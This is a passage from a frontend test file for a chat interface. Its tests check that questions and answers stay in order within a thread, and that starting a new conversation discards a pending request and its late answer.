    // Wait for answer 2 to be in the thread.
    await waitFor(() => expect(screen.getAllByText(/Rayleigh scattering/)).toHaveLength(2));

    // Both questions and both answers stay in the thread, in order.
    const questions = within(chat.thread)
      .getAllByText(/^(why is the sky blue\?|and at sunset\?)$/)
      .map((q) => q.textContent);
    expect(questions).toEqual(['why is the sky blue?', 'and at sunset?']);
    expect(chat.calls.map(sessionHeader)).toEqual([undefined, 'sess-1']);
  });

  it('clears the pending question and the loading state on New conversation, and the late answer does not appear', async () => {
    let release: (r: Response) => void = () => {};
    let queries = 0;
    const chat = await mountChat((call) => {
      if (!call.url.endsWith('/query')) return json(404, {});
      queries += 1;
      if (queries === 1) return json(200, groundedAnswer);
      return new Promise<Response>((resolve) => {
        release = resolve;
      });
    });

    await askQuestion(chat, 'first question');
    await screen.findByText(/Rayleigh scattering/);
    await askQuestion(chat, 'second question');
    expect(await screen.findByRole('button', { name: 'Stop' })).toBeInTheDocument();
    expect(screen.getAllByText('second question')).toHaveLength(1);

    await chat.user.click(screen.getByRole('button', { name: 'New conversation' }));

    expect(screen.queryByRole('button', { name: 'Stop' })).not.toBeInTheDocument();
    expect(screen.queryByText('second question')).not.toBeInTheDocument();
    await act(async () => {
      release(json(200, { ...groundedAnswer, answer: 'LATE ANSWER' }));
    });
    expect(screen.queryByText(/LATE ANSWER/)).not.toBeInTheDocument();
    expect(screen.queryByText('first question')).not.toBeInTheDocument();
    // The late answer did not put the question back either.
    expect(chat.input).toHaveValue('');
  });
});
